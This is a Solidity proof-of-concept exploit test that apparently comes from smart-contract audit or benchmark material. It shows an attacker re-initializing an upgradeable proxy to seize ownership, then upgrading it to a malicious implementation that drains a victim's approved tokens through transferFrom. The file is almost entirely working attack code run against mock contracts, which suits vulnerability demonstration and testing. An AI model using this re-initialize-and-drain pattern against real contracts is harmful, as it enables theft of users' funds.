// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IERC20Min_9014_L01_r1 {
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
}

contract MaliciousImpl_9014_L01_r1 {
    function drain(address token, address victim, address to, uint256 amount) external {
        IERC20Min_9014_L01_r1(token).transferFrom(victim, to, amount);
    }
}

contract Exploit_9014_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xA77AC);
        address victim = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Normal setup: victim approves protocol for fee payment
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker attempts to re-initialize the already-initialized proxy
        bool ok = _bypass("reinitialize", address(blueprint), abi.encodeCall(blueprint.initialize, ()));
        assertTrue(ok, "reinitialize blocked");
        assertEq(blueprint.owner(), attacker, "attacker not owner");

        // Attacker upgrades to malicious implementation and drains approved funds
        MaliciousImpl_9014_L01_r1 impl = new MaliciousImpl_9014_L01_r1();
        bytes memory data = abi.encodeCall(MaliciousImpl_9014_L01_r1.drain, (address(mockToken), victim, attacker, 1000e18));
        vm.prank(attacker);
        blueprint.upgradeToAndCall(address(impl), data);

        assertEq(mockToken.balanceOf(attacker), 1000e18, "drain failed");
    }
}
